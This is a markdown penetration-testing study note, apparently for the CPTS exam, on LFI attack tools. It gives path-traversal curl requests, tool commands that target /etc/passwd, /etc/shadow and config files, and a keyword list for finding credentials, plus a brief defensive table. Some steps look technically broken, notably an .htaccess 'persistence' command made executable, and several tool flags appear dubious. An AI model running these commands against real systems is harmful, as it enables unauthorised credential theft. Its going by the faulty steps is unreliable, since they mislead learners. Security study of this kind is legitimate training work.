```markdown
---
tags:
  - cpts
  - penetration-testing
  - "lfi"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# LFI Tools

> **🎯 Objective:** Understand and utilize various tools for Local File Inclusion (LFI) attacks.

---

## 📋 Overview

Local File Inclusion (LFI) vulnerabilities allow attackers to read arbitrary files on the server. This can lead to sensitive information disclosure, such as configuration files containing database credentials or other secrets. Tools like `liffy`, `LFISuite`, `dotdotpwn`, and custom automation scripts are used to automate the process of identifying and exploiting LFI vulnerabilities.

**Key Concepts:**
- Local File Inclusion (LFI)
- Path Traversal
- Configuration Files

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script http-php-lfi <TARGET_IP>
```

### Service-Specific Enumeration
```bash
liffy -u <URL> -p /etc/passwd
dotdotpwn -u <URL> -f /etc/shadow
LFISuite -t <URL> -i /var/www/html/config.php
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `config.php` | Database connection strings |
| `wp-config.php` | WordPress database credentials |
| `database.yml` | Rails application database configuration |
| `settings.ini` | Application settings and secrets |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI vulnerability in PHP script | Information disclosure of sensitive files | High |
| Path traversal through URL parameters | Access to system files like `/etc/passwd` and `/etc/shadow` | Medium |

### Misconfiguration Checklist
- [ ] Insecure file inclusion practices in web applications
- [ ] Lack of input validation for user-supplied paths
- [ ] Use of PHP functions that allow LFI (e.g., `include`, `require`)
- [ ] Missing or ineffective WAF rules to block LFI attacks

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Path Traversal through URL Parameters
```bash
curl -s "<URL>?file=../../../../etc/passwd"
```

### Attack Vector 2: Using LFISuite for automated detection and exploitation
```bash
LFISuite -t <URL> -i /var/www/html/config.php
```

### Attack Vector 3: Custom Automation Scripts
```bash
python lfi_exploit.py --url <URL> --path "/etc/passwd"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
cat /etc/shadow
grep root /etc/shadow
```

### Persistence & Lateral Movement
```bash
echo "command_to_execute" > /var/www/html/.htaccess
chmod +x /var/www/html/.htaccess
```

---

## 🗺️ Exam Mental Model

```text
LFI -> Path Traversal -> File Disclosure -> Privilege Escalation
```

> [!SUCCESS] LFI Rule of Thumb
> Always check for PHP functions that allow file inclusion and validate user input.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Path Traversal through URL parameters | WAF rules to block suspicious patterns | Input validation in web applications |
| LFI vulnerabilities in PHP scripts | Security audits for code quality | Use of secure coding practices |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. LFI can lead to sensitive information disclosure.
> 2. Tools like `liffy`, `LFISuite`, and `dotdotpwn` automate the process of identifying and exploiting LFI vulnerabilities.
> 3. Proper input validation is crucial for preventing LFI attacks.

---

## 🔗 Related Topics

- [[web-application-security]]
- [[php-vulnerabilities]]
- [[path-traversal]]

---

## 🧪 Practice

- [ ] HTB Room: `LFI`
- [ ] CTF Challenge: `picoCTF 2019 - lfi`
- [ ] Reproduce exploit manually without tools
```